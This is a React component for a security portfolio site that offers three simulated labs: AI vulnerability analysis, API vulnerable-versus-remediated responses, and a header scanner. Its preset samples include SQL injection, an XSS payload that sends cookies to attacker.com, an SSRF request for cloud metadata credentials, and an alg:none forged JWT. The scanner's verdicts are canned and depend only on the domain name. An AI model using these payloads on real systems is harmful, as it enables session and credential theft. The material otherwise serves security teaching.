import React, { useState } from 'react';
import { Terminal, Shield, Play, Code, CheckCircle, AlertTriangle, Copy, RefreshCw, Cpu, Layers, Sparkles, Send } from 'lucide-react';

interface InteractiveSecurityLabsProps {
  initialLabId?: string;
}

export const InteractiveSecurityLabs: React.FC<InteractiveSecurityLabsProps> = ({ initialLabId }) => {
  const [activeTab, setActiveTab] = useState<'securetrack' | 'api-lab' | 'header-scanner'>(
    initialLabId === 'api-sec-lab' ? 'api-lab' :
    initialLabId === 'security-automation' ? 'header-scanner' : 'securetrack'
  );

  // --- State for SecureTrack AI Simulator ---
  const [vulnInput, setVulnInput] = useState<string>(
    "GET /api/v1/user/account?id=10492 HTTP/1.1 - Accessing user details without session ownership validation"
  );
  const [analyzing, setAnalyzing] = useState(false);
  const [analysisResult, setAnalysisResult] = useState<any>({
    vulnerabilityName: "Broken Access Control (IDOR)",
    severity: "High",
    cvssScore: "8.5",
    cwe: "CWE-639: Authorization Bypass via User-Controlled Key",
    threatVector: "REST API Endpoint Parameter Tampering",
    businessImpact: "Allows authenticated users to view confidential records, personal data, and transaction histories of arbitrary users across the platform.",
    remediationCode: `// Secure Authorization Check in Controller
const record = await db.getUserAccount(req.params.id);
if (!record) return res.status(404).json({ error: "Record not found" });

// Assert user session owns the record
if (record.owner_id !== req.user.id && req.user.role !== 'ADMIN') {
  return res.status(403).json({ error: "Forbidden: You do not own this resource" });
}`,
    mitigationSteps: [
      "Validate user authorization against session token on server-side for every API endpoint.",
      "Use indirect cryptographically strong UUIDs instead of auto-incrementing integer IDs.",
      "Enforce unit tests verifying tenant data isolation."
    ]
  });

  // Preset sample options for SecureTrack
  const sampleScenarios = [
    {
      title: "IDOR / Broken Access Control",
      text: "GET /api/v1/user/account?id=10492 HTTP/1.1 - Accessing user details without session ownership validation"
    },
    {
      title: "SQL Injection in Search Query",
      text: "POST /api/v1/products/search - Payload: {'query': 'laptop\' OR \'1\'=\'1\' --'}"
    },
    {
      title: "XSS in Comment Field",
      text: "POST /api/v1/feedback - Payload: {'comment': '<script>fetch(\"http://attacker.com/steal?c=\"+document.cookie)</script>'}"
    },
    {
      title: "SSRF in Webhook Importer",
      text: "POST /api/v1/import-url - Payload: {'url': 'http://169.254.169.254/latest/meta-data/iam/security-credentials/'}"
    }
  ];

  const runAiAnalysis = async (inputText?: string) => {
    const textToAnalyze = inputText || vulnInput;
    if (!textToAnalyze) return;

    setAnalyzing(true);
    try {
      const response = await fetch('/api/ai-analyze-vuln', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          vulnerabilityInput: textToAnalyze,
          targetType: "Web Application & REST API"
        })
      });
      const data = await response.json();
      if (data.success && data.analysis) {
        setAnalysisResult(data.analysis);
      }
    } catch (err) {
      console.error("Analysis request error:", err);
    } finally {
      setAnalyzing(false);
    }
  };

  // --- State for API Lab Simulator ---
  const [selectedApiCase, setSelectedApiCase] = useState<number>(0);
  const apiCases = [
    {
      name: "BOLA / IDOR Verification",
      endpoint: "GET /api/v1/orders/88492",
      auth: "Bearer eyJhbGciOiJIUzI1Ni...",
      vulnerableResponse: `{
  "status": 200,
  "orderId": 88492,
  "ownerEmail": "victim_executive@enterprise.com",
  "creditCardLast4": "4242",
  "totalAmount": 14500.00,
  "vulnerability": "BOLA: Returned order belonging to another user without checking JWT sub"
}`,
      remediatedResponse: `{
  "status": 403,
  "error": "Forbidden",
  "message": "User ID in JWT (usr_991) does not match requested order owner (usr_102).",
  "timestamp": "2026-08-02T12:00:00Z"
}`
    },
    {
      name: "JWT Signature Stripping (Alg: None)",
      endpoint: "POST /api/v1/admin/settings",
      auth: "Bearer eyJhbGciOiJub25lIn0.eyJ1c2VyIjoia2FydW4iLCJyb2xlIjoiYWRtaW4ifQ.",
      vulnerableResponse: `{
  "status": 200,
  "message": "Admin configuration updated successfully",
  "vulnerability": "JWT signature verification bypassed due to 'none' algorithm support"
}`,
      remediatedResponse: `{
  "status": 401,
  "error": "Unauthorized",
  "message": "Algorithm 'none' is explicitly disallowed. RS256/HS256 required.",
  "timestamp": "2026-08-02T12:00:00Z"
}`
    },
    {
      name: "Mass Assignment Admin Escalation",
      endpoint: "POST /api/v1/auth/signup",
      auth: "None",
      vulnerableResponse: `{
  "status": 201,
  "user": {
    "id": 105,
    "email": "newuser@domain.com",
    "is_admin": true,
    "role": "SUPERUSER"
  },
  "vulnerability": "Client bound is_admin parameter directly into ORM model"
}`,
      remediatedResponse: `{
  "status": 201,
  "user": {
    "id": 105,
    "email": "newuser@domain.com",
    "is_admin": false,
    "role": "USER"
  },
  "note": "Privileged field 'is_admin' stripped by DTO whitelist validator."
}`
    }
  ];

  // --- State for Header Scanner ---
  const [targetDomain, setTargetDomain] = useState<string>("https://app.tcs.com");
  const [scanning, setScanning] = useState<boolean>(false);
  const [scanOutput, setScanOutput] = useState<any>({
    url: "https://app.tcs.com",
    score: "100%",
    status: "EXCELLENT HARDENING",
    headers: [
      { name: "Strict-Transport-Security", status: "PASS", value: "max-age=31536000; includeSubDomains" },
      { name: "Content-Security-Policy", status: "PASS", value: "default-src 'self'; script-src 'self'" },
      { name: "X-Frame-Options", status: "PASS", value: "DENY" },
      { name: "X-Content-Type-Options", status: "PASS", value: "nosniff" },
      { name: "Referrer-Policy", status: "PASS", value: "strict-origin-when-cross-origin" },
      { name: "Permissions-Policy", status: "PASS", value: "geolocation=(), camera=()" }
    ]
  });

  const handleScanHeader = () => {
    setScanning(true);
    setTimeout(() => {
      setScanning(false);
      const isWeak = targetDomain.includes("test") || targetDomain.includes("insecure");
      if (isWeak) {
        setScanOutput({
          url: targetDomain,
          score: "40%",
          status: "VULNERABLE HARDENING",
          headers: [
            { name: "Strict-Transport-Security", status: "FAIL", value: "Missing (Vulnerable to MITM & SSL Stripping)" },
            { name: "Content-Security-Policy", status: "FAIL", value: "Missing (High Risk for Reflected/Stored XSS)" },
            { name: "X-Frame-Options", status: "FAIL", value: "Missing (Vulnerable to Clickjacking)" },
            { name: "X-Content-Type-Options", status: "PASS", value: "nosniff" },
            { name: "Referrer-Policy", status: "FAIL", value: "no-referrer-when-downgrade (Information leakage)" },
            { name: "Permissions-Policy", status: "FAIL", value: "Missing" }
          ]
        });
      } else {
        setScanOutput({
          url: targetDomain,
          score: "100%",
          status: "EXCELLENT HARDENING",
          headers: [
            { name: "Strict-Transport-Security", status: "PASS", value: "max-age=31536000; includeSubDomains" },
            { name: "Content-Security-Policy", status: "PASS", value: "default-src 'self'; script-src 'self'" },
            { name: "X-Frame-Options", status: "PASS", value: "DENY" },
            { name: "X-Content-Type-Options", status: "PASS", value: "nosniff" },
            { name: "Referrer-Policy", status: "PASS", value: "strict-origin-when-cross-origin" },
            { name: "Permissions-Policy", status: "PASS", value: "geolocation=(), camera=()" }
          ]
        });
      }
    }, 800);
  };

  return (
    <section id="labs" className="py-20 bg-[#0a0a0a] border-t border-zinc-800/80 relative">
      <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
        
        {/* Section Title */}
        <div className="text-center max-w-3xl mx-auto mb-12">
          <div className="inline-flex items-center gap-2 px-3 py-1 rounded-sm bg-zinc-900 border border-zinc-800 text-zinc-400 font-mono text-xs font-semibold uppercase tracking-wider mb-3">
            <Sparkles className="w-3.5 h-3.5 text-emerald-400" />
            <span>Interactive Security Engineering Sandbox</span>
          </div>
          <h2 className="text-3xl sm:text-4xl font-light text-zinc-100 font-sans tracking-tight">
            Interactive Security Labs
          </h2>
          <p className="text-zinc-400 text-sm sm:text-base mt-2 font-sans">
            Experience Karun's technical project workflows live: AI vulnerability reporting, REST API security diff verification, and HTTP security header audits.
          </p>

          {/* Lab Selector Tabs */}
          <div className="flex justify-center mt-8">
            <div className="inline-flex p-1 bg-zinc-900 border border-zinc-800 rounded-md space-x-1">
              <button
                onClick={() => setActiveTab('securetrack')}
                className={`px-4 py-2 text-xs font-mono font-bold uppercase tracking-wider rounded-sm transition-all flex items-center gap-2 ${
                  activeTab === 'securetrack'
                    ? 'bg-zinc-100 text-[#0a0a0a] shadow-md'
                    : 'text-zinc-400 hover:text-zinc-100'
                }`}
              >
                <Cpu className="w-4 h-4" />
                <span>SecureTrack AI</span>
              </button>

              <button
                onClick={() => setActiveTab('api-lab')}
                className={`px-4 py-2 text-xs font-mono font-bold uppercase tracking-wider rounded-sm transition-all flex items-center gap-2 ${
                  activeTab === 'api-lab'
                    ? 'bg-zinc-100 text-[#0a0a0a] shadow-md'
                    : 'text-zinc-400 hover:text-zinc-100'
                }`}
              >
                <Layers className="w-4 h-4" />
                <span>API Security Diff</span>
              </button>

              <button
                onClick={() => setActiveTab('header-scanner')}
                className={`px-4 py-2 text-xs font-mono font-bold uppercase tracking-wider rounded-sm transition-all flex items-center gap-2 ${
                  activeTab === 'header-scanner'
                    ? 'bg-zinc-100 text-[#0a0a0a] shadow-md'
                    : 'text-zinc-400 hover:text-zinc-100'
                }`}
              >
                <Terminal className="w-4 h-4" />
                <span>Header Scanner</span>
              </button>
            </div>
          </div>
        </div>

        {/* LAB 1: SecureTrack AI Vulnerability Inspector */}
        {activeTab === 'securetrack' && (
          <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
            
            {/* Input Controls */}
            <div className="lg:col-span-5 space-y-4 bg-[#121215] p-6 rounded-lg border border-zinc-800">
              <div>
                <h3 className="text-base font-normal text-zinc-100 font-sans flex items-center gap-2">
                  <Shield className="w-4 h-4 text-emerald-400" />
                  Select or Input Finding Text
                </h3>
                <p className="text-xs text-zinc-400 mt-1 font-sans">
                  SecureTrack parses raw security logs or request text using AI to generate CVSS v3.1 scores, CWE alignment, and code fixes.
                </p>
              </div>

              {/* Sample Buttons */}
              <div className="space-y-2">
                <label className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest font-bold">Preset Scenarios:</label>
                <div className="grid grid-cols-1 gap-2">
                  {sampleScenarios.map((scen, idx) => (
                    <button
                      key={idx}
                      onClick={() => {
                        setVulnInput(scen.text);
                        runAiAnalysis(scen.text);
                      }}
                      className="p-2.5 rounded-sm bg-zinc-900 hover:bg-zinc-800 border border-zinc-800 hover:border-zinc-700 text-left transition-all"
                    >
                      <div className="text-xs font-bold text-emerald-400 font-mono">{scen.title}</div>
                      <div className="text-[11px] text-zinc-400 font-mono truncate">{scen.text}</div>
                    </button>
                  ))}
                </div>
              </div>

              {/* Custom Input */}
              <div className="space-y-2 pt-2">
                <label className="text-[10px] font-mono text-zinc-500 uppercase tracking-widest font-bold">Custom Security Finding Input:</label>
                <textarea
                  value={vulnInput}
                  onChange={(e) => setVulnInput(e.target.value)}
                  rows={3}
                  className="w-full p-3 rounded-sm bg-[#08080a] border border-zinc-800 text-xs font-mono text-emerald-300 focus:border-zinc-700 focus:outline-none"
                  placeholder="Paste raw request, scan output or flaw description..."
                />
              </div>

              <button
                onClick={() => runAiAnalysis()}
                disabled={analyzing}
                className="w-full py-3 rounded-sm bg-zinc-100 hover:bg-white text-[#0a0a0a] font-bold text-xs font-mono uppercase tracking-wider flex items-center justify-center gap-2 transition-all disabled:opacity-50 shadow-sm"
              >
                {analyzing ? <RefreshCw className="w-4 h-4 animate-spin text-zinc-900" /> : <Play className="w-4 h-4 fill-current" />}
                <span>{analyzing ? 'AI Generating Assessment...' : 'Run SecureTrack AI Analysis'}</span>
              </button>
            </div>

            {/* Output Display */}
            <div className="lg:col-span-7 bg-[#08080a] p-6 rounded-lg border border-zinc-800 font-mono space-y-4">
              
              {/* Header result row */}
              <div className="flex flex-wrap items-center justify-between pb-4 border-b border-zinc-800 gap-2">
                <div>
                  <span className="text-[10px] text-zinc-500 uppercase tracking-widest">Vulnerability Identified:</span>
                  <h4 className="text-base font-bold text-zinc-100">
                    {analysisResult?.vulnerabilityName}
                  </h4>
                </div>
                <div className="flex items-center gap-2">
                  <span className={`px-2.5 py-1 rounded-sm text-xs font-bold uppercase ${
                    analysisResult?.severity === 'Critical' ? 'bg-rose-950/60 text-rose-300 border border-rose-800/80' :
                    analysisResult?.severity === 'High' ? 'bg-amber-950/60 text-amber-300 border border-amber-800/80' :
                    'bg-zinc-800 text-zinc-300 border border-zinc-700'
                  }`}>
                    {analysisResult?.severity} • CVSS {analysisResult?.cvssScore}
                  </span>
                </div>
              </div>

              {/* CWE & Vector */}
              <div className="grid grid-cols-2 gap-4 text-xs">
                <div className="p-3 bg-zinc-900/60 rounded-sm border border-zinc-800">
                  <span className="text-zinc-500 text-[10px] uppercase tracking-wider">CWE Standard:</span>
                  <p className="text-emerald-400 font-bold mt-1">{analysisResult?.cwe}</p>
                </div>
                <div className="p-3 bg-zinc-900/60 rounded-sm border border-zinc-800">
                  <span className="text-zinc-500 text-[10px] uppercase tracking-wider">Threat Vector:</span>
                  <p className="text-amber-400 font-bold mt-1">{analysisResult?.threatVector}</p>
                </div>
              </div>

              {/* Impact */}
              <div>
                <span className="text-[10px] text-zinc-500 uppercase tracking-widest">Business Impact Summary:</span>
                <p className="text-xs text-zinc-300 bg-zinc-900/40 p-3 rounded-sm border border-zinc-800 mt-1 leading-relaxed font-sans">
                  {analysisResult?.businessImpact}
                </p>
              </div>

              {/* Code Fix */}
              {analysisResult?.remediationCode && (
                <div>
                  <span className="text-[10px] text-zinc-500 uppercase tracking-widest">Recommended Developer Code Remediation:</span>
                  <div className="mt-1 bg-[#050507] p-3 rounded-sm border border-zinc-800 text-[11px] text-emerald-300/90 overflow-x-auto">
                    <pre>{analysisResult.remediationCode}</pre>
                  </div>
                </div>
              )}

              {/* Steps */}
              {analysisResult?.mitigationSteps && (
                <div>
                  <span className="text-[10px] text-zinc-500 uppercase tracking-widest">Required Mitigation Steps:</span>
                  <ul className="mt-1 space-y-1 text-xs text-zinc-300">
                    {analysisResult.mitigationSteps.map((step: string, idx: number) => (
                      <li key={idx} className="flex items-start gap-2">
                        <CheckCircle className="w-3.5 h-3.5 text-emerald-400 flex-shrink-0 mt-0.5" />
                        <span className="font-sans">{step}</span>
                      </li>
                    ))}
                  </ul>
                </div>
              )}

            </div>

          </div>
        )}

        {/* LAB 2: API Security Diff Tester */}
        {activeTab === 'api-lab' && (
          <div className="bg-[#121215] p-6 rounded-lg border border-zinc-800 space-y-6">
            
            {/* Selector */}
            <div className="flex flex-wrap items-center justify-between gap-4 border-b border-zinc-800 pb-4">
              <div>
                <h3 className="text-base font-normal text-zinc-100 font-sans">
                  OWASP API Security Top 10 Test Cases
                </h3>
                <p className="text-xs text-zinc-400 font-sans">
                  Compare vulnerable endpoint responses against remediated code outputs built in Karun's API Lab.
                </p>
              </div>

              <div className="flex flex-wrap gap-2">
                {apiCases.map((c, idx) => (
                  <button
                    key={idx}
                    onClick={() => setSelectedApiCase(idx)}
                    className={`px-3 py-1.5 rounded-sm text-xs font-mono uppercase tracking-wider transition-all ${
                      selectedApiCase === idx
                        ? 'bg-zinc-100 text-[#0a0a0a] font-bold'
                        : 'bg-zinc-900 text-zinc-400 hover:text-zinc-100 border border-zinc-800'
                    }`}
                  >
                    {c.name}
                  </button>
                ))}
              </div>
            </div>

            {/* Current Selected Info */}
            <div className="flex items-center gap-4 text-xs font-mono bg-zinc-900/60 p-3 rounded-sm border border-zinc-800 text-zinc-300">
              <span className="text-emerald-400 font-bold">Endpoint:</span>
              <span>{apiCases[selectedApiCase].endpoint}</span>
              <span className="text-zinc-600">|</span>
              <span className="text-amber-400 font-bold">Auth Header:</span>
              <span className="truncate max-w-md text-zinc-400">{apiCases[selectedApiCase].auth}</span>
            </div>

            {/* Side-by-side Response Diff */}
            <div className="grid grid-cols-1 md:grid-cols-2 gap-6 font-mono text-xs">
              
              {/* Vulnerable Side */}
              <div className="space-y-2">
                <div className="flex items-center justify-between text-rose-300 font-bold bg-rose-950/40 p-2 rounded-sm border border-rose-800/60">
                  <span className="flex items-center gap-1.5">
                    <AlertTriangle className="w-4 h-4 text-rose-400" /> Unsecured Response (Vulnerable)
                  </span>
                  <span className="text-[10px] uppercase">HTTP 200 OK</span>
                </div>
                <div className="bg-[#08080a] p-4 rounded-md border border-rose-900/40 text-rose-300/90 leading-relaxed overflow-x-auto min-h-[200px]">
                  <pre>{apiCases[selectedApiCase].vulnerableResponse}</pre>
                </div>
              </div>

              {/* Remediated Side */}
              <div className="space-y-2">
                <div className="flex items-center justify-between text-emerald-300 font-bold bg-emerald-950/40 p-2 rounded-sm border border-emerald-800/60">
                  <span className="flex items-center gap-1.5">
                    <CheckCircle className="w-4 h-4 text-emerald-400" /> Remediated Response (Secured)
                  </span>
                  <span className="text-[10px] uppercase">HTTP 403 Forbidden</span>
                </div>
                <div className="bg-[#08080a] p-4 rounded-md border border-emerald-900/40 text-emerald-300/90 leading-relaxed overflow-x-auto min-h-[200px]">
                  <pre>{apiCases[selectedApiCase].remediatedResponse}</pre>
                </div>
              </div>

            </div>

          </div>
        )}

        {/* LAB 3: Security Header Scanner */}
        {activeTab === 'header-scanner' && (
          <div className="bg-[#121215] p-6 rounded-lg border border-zinc-800 space-y-6">
            
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-4 border-b border-zinc-800 pb-4">
              <div>
                <h3 className="text-base font-normal text-zinc-100 font-sans flex items-center gap-2">
                  <Terminal className="w-4 h-4 text-emerald-400" />
                  Python Security Header Inspection Engine
                </h3>
                <p className="text-xs text-zinc-400 font-sans">
                  Automated header validator verifying CSP, HSTS, X-Frame-Options, and anti-clickjacking flags.
                </p>
              </div>

              {/* Target Domain Input */}
              <div className="flex items-center gap-2 w-full md:w-auto">
                <input
                  type="text"
                  value={targetDomain}
                  onChange={(e) => setTargetDomain(e.target.value)}
                  className="px-3 py-2 rounded-sm bg-[#08080a] border border-zinc-800 text-xs font-mono text-emerald-300 w-full md:w-64 focus:outline-none focus:border-zinc-700"
                  placeholder="https://domain.com (try 'test.insecure')"
                />
                <button
                  onClick={handleScanHeader}
                  disabled={scanning}
                  className="px-4 py-2 rounded-sm bg-zinc-100 hover:bg-white text-[#0a0a0a] font-bold text-xs font-mono uppercase tracking-wider flex items-center gap-1.5 flex-shrink-0"
                >
                  {scanning ? <RefreshCw className="w-3.5 h-3.5 animate-spin" /> : <Send className="w-3.5 h-3.5" />}
                  <span>Scan</span>
                </button>
              </div>
            </div>

            {/* Results Grid */}
            <div className="space-y-4 font-mono">
              <div className="flex items-center justify-between bg-zinc-900/80 p-3 rounded-sm border border-zinc-800 text-xs">
                <div>
                  <span className="text-zinc-500">Target Scanned:</span>
                  <span className="text-zinc-200 font-bold ml-2">{scanOutput.url}</span>
                </div>
                <div className="flex items-center gap-3">
                  <span className="text-zinc-500">Hardening Score:</span>
                  <span className={`px-2.5 py-0.5 rounded-sm font-bold ${
                    scanOutput.score === '100%' ? 'bg-emerald-950/60 text-emerald-400 border border-emerald-800/60' : 'bg-rose-950/60 text-rose-400 border border-rose-800/60'
                  }`}>
                    {scanOutput.score} ({scanOutput.status})
                  </span>
                </div>
              </div>

              {/* Table of Headers */}
              <div className="overflow-x-auto">
                <table className="w-full text-left text-xs border-collapse">
                  <thead>
                    <tr className="border-b border-zinc-800 text-zinc-500 uppercase text-[10px] tracking-wider">
                      <th className="py-2.5 px-3">Header Name</th>
                      <th className="py-2.5 px-3">Status</th>
                      <th className="py-2.5 px-3">Configured Value / Impact</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-zinc-800/60">
                    {scanOutput.headers.map((h: any, idx: number) => (
                      <tr key={idx} className="hover:bg-zinc-900/40">
                        <td className="py-2.5 px-3 font-bold text-zinc-200">{h.name}</td>
                        <td className="py-2.5 px-3">
                          <span className={`px-2 py-0.5 rounded-sm text-[10px] font-bold ${
                            h.status === 'PASS' ? 'bg-emerald-950/60 text-emerald-400' : 'bg-rose-950/60 text-rose-400'
                          }`}>
                            {h.status}
                          </span>
                        </td>
                        <td className={`py-2.5 px-3 text-xs ${h.status === 'PASS' ? 'text-zinc-300' : 'text-rose-300'}`}>
                          {h.value}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            </div>

          </div>
        )}

      </div>
    </section>
  );
};
